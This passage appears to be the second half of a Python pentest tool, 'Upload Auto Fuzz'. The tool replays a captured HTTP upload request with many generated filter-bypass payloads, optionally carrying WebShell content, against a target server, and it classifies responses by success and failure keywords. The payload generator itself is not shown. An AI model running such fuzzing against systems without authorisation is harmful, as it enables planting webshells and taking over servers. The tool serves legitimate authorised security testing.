            end_idx = start_idx + len(boundary_marker) + len(part)
            return start_idx, end_idx, part

    return None, None, None


def build_request_from_raw(raw_request, upload_part_payload):
    """
    Build a complete HTTP request by replacing the upload part with a fuzzed payload.

    Args:
        raw_request: The original raw HTTP request string
        upload_part_payload: The fuzzed upload part (from payload.txt template)

    Returns:
        Tuple of (url, method, headers, body) ready for requests library
    """
    method, path, headers, body, host, scheme = parse_raw_request(raw_request)

    url = '{}://{}{}'.format(scheme, host, path)

    # Remove host header (requests will set it)
    if 'Host' in headers:
        del headers['Host']
    if 'host' in headers:
        del headers['host']

    # Remove content-length (requests will recalculate)
    if 'Content-Length' in headers:
        del headers['Content-Length']
    if 'content-length' in headers:
        del headers['Content-Length']

    # Find the boundary
    content_type = headers.get('Content-Type', headers.get('content-type', ''))
    boundary = None
    if 'boundary=' in content_type:
        boundary = content_type.split('boundary=')[-1].strip()

    if boundary:
        # Find and replace the upload file part in the body
        upload_start, upload_end, upload_content = find_upload_part_in_request(body, boundary)

        if upload_content is not None:
            # Replace the original upload part with the fuzzed payload
            new_body = body[:upload_start] + '--' + boundary + upload_part_payload + body[upload_end:]
            body = new_body

    return url, method, headers, body


def send_request(url, method, headers, body, timeout=10, proxies=None, allow_redirects=False):
    """
    Send an HTTP request and return the response.

    Args:
        url: Target URL
        method: HTTP method
        headers: Headers dict
        body: Request body string
        timeout: Request timeout in seconds
        proxies: Proxy dict
        allow_redirects: Whether to follow redirects

    Returns:
        requests.Response object or None on error
    """
    try:
        kwargs = {
            'method': method,
            'url': url,
            'headers': headers,
            'data': body.encode('utf-8', errors='replace') if isinstance(body, str) else body,
            'timeout': timeout,
            'verify': False,
            'allow_redirects': allow_redirects,
        }
        if proxies:
            kwargs['proxies'] = proxies

        response = req_lib.request(**kwargs)
        return response
    except req_lib.exceptions.Timeout:
        pass
    except req_lib.exceptions.ConnectionError:
        return None
    except Exception:
        return None


# =============================================================================
# Result Analysis
# =============================================================================

# Keywords that may indicate successful upload
SUCCESS_KEYWORDS = [
    'uploadsuccess', 'file_save', 'uploaded successfully',
    '文件上传成功', '上传成功', '保存成功',
    'upload ok', 'file uploaded',
    'upload/', 'uploaded_file', 'file_path',
    '../upload/', '/upload/',
]

# Patterns that strongly indicate successful upload (in response body)
SUCCESS_PATTERNS = [
    '<img src="../upload/', '<img src="/upload/',
    'src="../upload/', 'src="/upload/',
    'href="../upload/', 'href="/upload/',
    'upload/', 'file_path', 'filepath',
    '文件上传成功', '上传成功',
]

# Keywords that may indicate upload failure
FAIL_KEYWORDS = [
    'error', 'fail', 'denied', 'not allowed', 'invalid',
    'forbidden', 'blocked', 'reject', 'unauthorized',
    'extension', 'suffix', 'type not allowed',
    'not permitted', 'cannot upload',
    '文件类型不正确', '不允许上传', '上传失败', '禁止上传',
    '文件类型不符', '后缀不允许', '扩展名不允许',
    'mime类型不允许', '文件太大', '上传被禁止',
    'not an image', 'is not allowed', 'only allow',
    'illegal file', 'bad extension', 'wrong type',
    '文件已存在',
]

# Strong failure indicators (even one match = definite failure)
STRONG_FAIL_PATTERNS = [
    '文件类型不正确', '不允许上传', '上传失败', '禁止上传',
    '文件类型不符', '后缀不允许', '扩展名不允许',
    'not allowed', 'not permitted', 'cannot upload',
    'type not allowed', 'bad extension', 'illegal file',
    'is not allowed', 'upload fail', 'upload denied',
    'upload rejected', 'upload blocked', 'upload forbidden',
    'wrong type', 'invalid file', 'unauthorized upload',
    '文件太大', 'exceeds the maximum',
]


def analyze_response(response, payload_index):
    """
    Analyze HTTP response for signs of successful upload.

    Args:
        response: requests.Response object
        payload_index: Payload index number

    Returns:
        Dict with analysis results
    """
    if response is None:
        return {
            'index': payload_index,
            'status': 'ERROR',
            'status_code': 0,
            'length': 0,
            'indication': 'No response',
        }

    body_lower = response.text.lower()

    # Check for strong failure indicators first (definitive)
    for pattern in STRONG_FAIL_PATTERNS:
        if pattern.lower() in body_lower:
            return {
                'index': payload_index,
                'status': 'OK',
                'status_code': response.status_code,
                'length': len(response.content),
                'indication': 'LIKELY_FAIL',
                'fail_reason': pattern,
            }

    # Check for strong success indicators
    for pattern in SUCCESS_PATTERNS:
        if pattern.lower() in body_lower:
            return {
                'index': payload_index,
                'status': 'OK',
                'status_code': response.status_code,
                'length': len(response.content),
                'indication': 'LIKELY_SUCCESS',
                'success_reason': pattern,
            }

    # Check for success indicators
    success_score = 0
    fail_score = 0

    for kw in SUCCESS_KEYWORDS:
        if kw.lower() in body_lower:
            success_score += 1

    for kw in FAIL_KEYWORDS:
        if kw.lower() in body_lower:
            fail_score += 1

    # Determine indication
    if response.status_code == 200:
        if success_score > 0 and fail_score == 0:
            indication = 'LIKELY_SUCCESS'
        elif fail_score > 0:
            indication = 'LIKELY_FAIL'
        else:
            indication = 'UNCLEAR'
    elif response.status_code in [301, 302, 303, 307, 308]:
        indication = 'REDIRECT'
    elif response.status_code == 403:
        indication = 'FORBIDDEN'
    elif response.status_code == 500:
        indication = 'SERVER_ERROR'
    elif response.status_code >= 400:
        indication = 'CLIENT_ERROR'
    else:
        indication = 'UNCLEAR'

    return {
        'index': payload_index,
        'status': 'OK',
        'status_code': response.status_code,
        'length': len(response.content),
        'indication': indication,
        'success_score': success_score,
        'fail_score': fail_score,
    }


# =============================================================================
# Main Entry Point
# =============================================================================

def print_banner():
    banner = """
\033[36m
  _   _   _   _   _   _   _     _   _   _   _
 / \\ / \\ / \\ / \\ / \\ / \\ / \\   / \\ / \\ / \\ / \\
( U | p | l | o | a | d | _ ) ( A | u | t | o )
 \\_/ \\_/ \\_/ \\_/ \\_/ \\_/ \\_/   \\_/ \\_/ \\_/ \\_/
  _   _   _   _     _   _   _   _   _
 / \\ / \\ / \\ / \\   / \\ / \\ / \\ / \\ / \\
( F | u | z | z ) ( v | {} | . | {} )
 \\_/ \\_/ \\_/ \\_/   \\_/ \\_/ \\_/ \\_/ \\_/
\033[0m
\033[33m  File Upload Vulnerability Testing Tool v{}
  Author: Diger_Young 
\033[0m""".format(VERSION.split('.')[0], VERSION.split('.')[1], VERSION)
    print(banner)


def parse_args():
    parser = argparse.ArgumentParser(
        description='Upload Auto Fuzz - 文件上传漏洞自动化测试工具',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
使用示例:
  %(prog)s                          (使用默认的 request.txt 和 payload.txt)
  %(prog)s -r myreq.txt -p mypay.txt
  %(prog)s -l php asp
  %(prog)s --proxy http://127.0.0.1:8080
  %(prog)s --delay 0.5 --max-payloads 100
  %(prog)s --dry-run
        """
    )

    parser.add_argument('-r', '--request', default='request.txt',
                        help='原始 HTTP 请求文件路径 (默认: request.txt)')
    parser.add_argument('-p', '--payload', default='payload.txt',
                        help='上传部分模板文件路径 (默认: payload.txt)')
    parser.add_argument('-l', '--languages', nargs='+', default=['php', 'asp', 'aspx', 'jsp'],
                        choices=['php', 'asp', 'aspx', 'jsp'],
                        help='目标后端语言 (默认: 全部)')
    parser.add_argument('-o', '--output', default=None,
                        help='结果输出文件 (默认: 仅终端输出)')
    parser.add_argument('--proxy', default=None,
                        help='代理地址 (例如: http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=10,
                        help='请求超时时间，单位秒 (默认: 10)')
    parser.add_argument('--delay', type=float, default=0,
                        help='请求间隔时间，单位秒 (默认: 0)')
    parser.add_argument('--max-payloads', type=int, default=MAX_PAYLOADS_DEFAULT,
                        help='最大生成 payload 数量 (默认: {})'.format(MAX_PAYLOADS_DEFAULT))
    parser.add_argument('--dry-run', action='store_true',
                        help='仅生成 payload，不发送请求')
    parser.add_argument('--no-webshell', action='store_true',
                        help='不在 payload 中包含 WebShell 内容')
    parser.add_argument('--enable-strategies', nargs='+', default=None,
                        help='仅启用指定的绕过策略 (按名称)')
    parser.add_argument('--disable-strategies', nargs='+', default=None,
                        help='禁用指定的绕过策略 (按名称)')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='详细输出模式')
    parser.add_argument('--follow-redirects', action='store_true',
                        help='跟随 HTTP 重定向')

    return parser.parse_args()


def main():
    args = parse_args()

    print_banner()

    Logger.set_verbose(args.verbose)

    # Read request and payload files
    try:
        with open(args.request, 'r', encoding='utf-8', errors='replace') as f:
            raw_request = f.read()
        Logger.info("请求文件: {}".format(args.request))
    except IOError as e:
        Logger.error("无法读取请求文件 '{}': {}".format(args.request, str(e)))
        if args.request == 'request.txt':
            Logger.error("请在当前目录创建 'request.txt'，或使用 -r <路径> 指定文件")
        sys.exit(1)

    try:
        with open(args.payload, 'r', encoding='utf-8', errors='replace') as f:
            payload_template = f.read()
        Logger.info("Payload 文件: {}".format(args.payload))
    except IOError as e:
        Logger.error("无法读取 payload 文件 '{}': {}".format(args.payload, str(e)))
        if args.payload == 'payload.txt':
            Logger.error("请在当前目录创建 'payload.txt'，或使用 -p <路径> 指定文件")
        sys.exit(1)

    # Validate payload template
    if 'filename=' not in payload_template:
        Logger.error("Payload 模板必须包含 'filename=' 参数")
        sys.exit(1)

    # Configure
    FuzzConfig.reset()
    config = FuzzConfig()
    config.target_languages = args.languages
    config.max_payloads = args.max_payloads
    config.include_webshell = not args.no_webshell

    # Create output directory
    output_dir = 'output'
    os.makedirs(output_dir, exist_ok=True)

    # Enable/disable specific strategies
    if args.enable_strategies:
        for name in config.enabled_strategies:
            config.enable_strategy(name, name in args.enable_strategies)

    if args.disable_strategies:
        for name in args.disable_strategies:
            config.enable_strategy(name, False)

    # Setup proxy
    proxies = None
    if args.proxy:
        proxies = {
            'http': args.proxy,
            'https': args.proxy,
        }
        Logger.info("使用代理: {}".format(args.proxy))

    # Print configuration
    enabled_strategies = [k for k, v in config.enabled_strategies.items() if v]
    Logger.info("目标语言: {}".format(', '.join(config.target_languages)))
    Logger.info("已启用策略 ({}): {}".format(len(enabled_strategies), ', '.join(enabled_strategies)))
    Logger.info("最大 payload 数: {}".format(config.max_payloads))
    Logger.info("WebShell 内容: {}".format('已启用' if config.include_webshell else '已禁用'))

    # Generate payloads
    Logger.info("正在根据模板生成 payload...")
    factory = PayloadFactory(config)
    payloads = factory.generate_payloads(payload_template)
    Logger.info("共生成 {} 个 payload".format(len(payloads)))

    if args.dry_run:
        Logger.info("试运行模式 - 仅打印 payload 摘要，不发送请求")
        print()

        # Build strategy summary
        strategy_counts = {}
        strategy_descs = {}
        for name, strategy in factory._strategies.items():
            strategy_descs[name] = strategy.description

        for payload_text, strategy_name in payloads:
            if strategy_name not in strategy_counts:
                strategy_counts[strategy_name] = 0
            strategy_counts[strategy_name] += 1

        # Print summary table
        print("\033[36m{:<25s} {:>6s}  {}\033[0m".format("策略名称", "数量", "修改规则"))
        print("-" * 80)
        for name, count in sorted(strategy_counts.items(), key=lambda x: -x[1]):
            desc = strategy_descs.get(name, '')
            print("  \033[33m{:<23s}\033[0m {:>6d}  {}".format(name, count, desc))
        print("-" * 80)
        print("  \033[32m总计: {} 个 payload\033[0m".format(len(payloads)))

        # Save all payloads to file
        dry_run_file = os.path.join(output_dir, 'payloads_dry_run.txt')
        with open(dry_run_file, 'w', encoding='utf-8') as f:
            f.write("Upload Auto Fuzz - 试运行 Payload 列表\n")
            f.write("=" * 60 + "\n\n")
            for i, (payload_text, strategy_name) in enumerate(payloads):
                f.write("--- Payload #{} | 策略: {} ---\n".format(i + 1, strategy_name))
                f.write(payload_text + "\n\n")
        Logger.info("全部 payload 已保存至: {}".format(dry_run_file))
        return

    # Parse the raw request
    method, path, headers, body, host, scheme = parse_raw_request(raw_request)
    url = '{}://{}{}'.format(scheme, host, path)

    # Remove Host header for requests library
    headers_clean = {}
    for k, v in headers.items():
        if k.lower() not in ('host', 'content-length'):
            headers_clean[k] = v

    Logger.info("目标: {} {}".format(method, url))
    Logger.info("开始 Fuzz 测试...\n")

    # Results storage
    results = []
    interesting_payloads = []  # (result, payload_text)
    error_count = 0

    # Save first few responses for debugging
    debug_response_file = os.path.join(output_dir, 'debug_responses.txt')
    debug_response_count = 5
    debug_saved = 0

    # Clear debug file
    with open(debug_response_file, 'w', encoding='utf-8') as f:
        f.write("Upload Auto Fuzz - 调试响应包\n")
        f.write("目标: {} {}\n\n".format(method, url))

    # Progress bar helper
    total = len(payloads)

    def print_progress(current, total, bar_width=40):
        pct = current / total
        filled = int(bar_width * pct)
        bar = '\033[36m' + '#' * filled + '\033[0m' + '-' * (bar_width - filled)
        extra = ''
        if error_count > 0:
            extra = '  \033[31merr:{}\033[0m'.format(error_count)
        sys.stdout.write('\r  [{}] {}/{} ({:.0%}){}'.format(bar, current, total, pct, extra))
        sys.stdout.flush()

    # Send payloads
    for i, (payload, strategy_name) in enumerate(payloads):
        # Normalize payload line endings to \r\n for HTTP compliance
        payload_crlf = payload.replace('\r\n', '\n').replace('\n', '\r\n')

        # Build the full request body by replacing the upload part
        content_type_header = headers_clean.get('Content-Type', headers_clean.get('content-type', ''))
        boundary = None
        if 'boundary=' in content_type_header:
            boundary = content_type_header.split('boundary=')[-1].strip()

        if boundary:
            upload_start, upload_end, upload_content = find_upload_part_in_request(body, boundary)
            if upload_content is not None:
                # Ensure payload starts with \r\n (boundary separator)
                if not payload_crlf.startswith('\r\n'):
                    payload_crlf = '\r\n' + payload_crlf
                # Ensure payload ends with \r\n (separator before next boundary)
                if not payload_crlf.endswith('\r\n'):
                    payload_crlf = payload_crlf + '\r\n'
                new_body = body[:upload_start] + '--' + boundary + payload_crlf + body[upload_end:]
            else:
                new_body = body
        else:
            new_body = body

        # Send request
        response = send_request(
            url=url,
            method=method,
            headers=headers_clean,
            body=new_body,
            timeout=args.timeout,
            proxies=proxies,
            allow_redirects=args.follow_redirects,
        )

        # Analyze response
        result = analyze_response(response, i + 1)
        results.append(result)

        # Track errors
        if result['status'] == 'ERROR':
            error_count += 1

        # Save first few responses for debugging
        if response is not None and debug_saved < debug_response_count:
            with open(debug_response_file, 'a', encoding='utf-8') as f:
                _, ext, _ = extract_filename_parts(payload)
                f.write("=" * 60 + "\n")
                f.write("Payload #{} | 策略: {} | ext: {} | status: {} | code: {} | length: {} | indication: {}\n".format(
                    i + 1, strategy_name, ext or '?', result['status'], result['status_code'],
                    result['length'], result['indication']
                ))
                f.write("-- Request Payload --\n")
                f.write(payload[:800] + "\n")
                f.write("-- Response Headers --\n")
                for k, v in response.headers.items():
                    f.write("{}: {}\n".format(k, v))
                f.write("-- Response Body --\n")
                f.write(response.text + "\n\n")
            debug_saved += 1

        # Check for interesting results
        indication = result['indication']
        if indication in ('LIKELY_SUCCESS', 'REDIRECT'):
            interesting_payloads.append((result, payload, strategy_name))

        # Update progress bar
        print_progress(i + 1, total)

        # Delay between requests
        if args.delay > 0:
            time.sleep(args.delay)

    # Clear progress line and print summary
    print('\n')
    print("=" * 70)
    Logger.info("Fuzz 测试完成!")
    Logger.info("共发送 {} 个 payload (请求失败: {})".format(len(results), error_count))
    if debug_saved > 0:
        Logger.info("调试响应包已保存至: {} (前 {} 个)".format(debug_response_file, debug_saved))

    # Build strategy summary for fuzz results
    strategy_stats = {}
    strategy_descs = {}
    for name, strategy in factory._strategies.items():
        strategy_descs[name] = strategy.description

    for payload_text, strategy_name in payloads:
        if strategy_name not in strategy_stats:
            strategy_stats[strategy_name] = {'total': 0, 'success': 0, 'fail': 0, 'other': 0}
        strategy_stats[strategy_name]['total'] += 1

    for idx, (r, payload_text, sname) in enumerate(interesting_payloads):
        if sname in strategy_stats:
            strategy_stats[sname]['success'] += 1

    for r in results:
        ind = r['indication']
        # Find the strategy for this result index
        if r['index'] - 1 < len(payloads):
            _, sname = payloads[r['index'] - 1]
        else:
            sname = 'unknown'
        if sname in strategy_stats:
            if ind == 'LIKELY_FAIL':
                strategy_stats[sname]['fail'] += 1
            elif ind not in ('LIKELY_SUCCESS', 'REDIRECT'):
                strategy_stats[sname]['other'] += 1

    # Print strategy summary table
    print("\n\033[36m{:<22s} {:>5s} {:>5s} {:>5s}  {}\033[0m".format(
        "策略", "总数", "成功", "失败", "修改规则"))
    print("-" * 80)
    for name in sorted(strategy_stats.keys(), key=lambda x: strategy_stats[x]['success'], reverse=True):
        s = strategy_stats[name]
        desc = strategy_descs.get(name, '')
        if s['success'] > 0:
            color = '\033[32m'
        elif s['total'] == s['fail']:
            color = '\033[31m'
        else:
            color = '\033[33m'
        print("  {}{:<20s}\033[0m {:>5d} {:>5d} {:>5d}  {}".format(
            color, name, s['total'], s['success'], s['fail'], desc))
    print("-" * 80)
    total_success = sum(s['success'] for s in strategy_stats.values())
    total_all = sum(s['total'] for s in strategy_stats.values())
    print("  \033[32m总计: {} 个 payload, {} 个疑似绕过\033[0m".format(total_all, total_success))

    # Save interesting payloads to file
    if interesting_payloads:
        success_file = os.path.join(output_dir, 'payloads_success.txt')
        with open(success_file, 'w', encoding='utf-8') as f:
            f.write("Upload Auto Fuzz - 可疑绕过 Payload\n")
            f.write("=" * 60 + "\n")
            f.write("目标: {} {}\n".format(method, url))
            f.write("可疑结果数: {}\n\n".format(len(interesting_payloads)))
            for idx, (r, payload_text, sname) in enumerate(interesting_payloads):
                f.write("--- 策略: {} | 状态码: {} | 长度: {} | 判定: {} ---\n".format(
                    sname, r['status_code'], r['length'], r['indication']
                ))
                f.write(payload_text + "\n\n")
        Logger.info("可疑绕过 Payload 已保存至: {}".format(success_file))

    # Write output file if requested
    if args.output:
        try:
            with open(args.output, 'w', encoding='utf-8') as f:
                f.write("Upload Auto Fuzz 测试结果\n")
                f.write("=" * 60 + "\n\n")
                f.write("目标: {} {}\n".format(method, url))
                f.write("共发送 payload: {}\n\n".format(len(results)))

                for r in results:
                    f.write("Payload #{index}: 状态={status} 状态码={code} 长度={length} 判定={indication}\n".format(
                        index=r['index'],
                        status=r['status'],
                        code=r['status_code'],
                        length=r['length'],
                        indication=r['indication'],
                    ))

                if interesting_payloads:
                    f.write("\n可疑绕过 Payload:\n")
                    for idx, (r, payload_text, sname) in enumerate(interesting_payloads):
                        f.write("\n--- #{} | 策略: {} | 状态码: {} | 长度: {} | 判定: {} ---\n".format(
                            idx + 1, sname, r['status_code'], r['length'], r['indication']
                        ))
                        f.write(payload_text + "\n")

            Logger.info("结果已写入: {}".format(args.output))
        except IOError as e:
            Logger.error("无法写入输出文件: {}".format(str(e)))


if __name__ == "__main__":
    main()
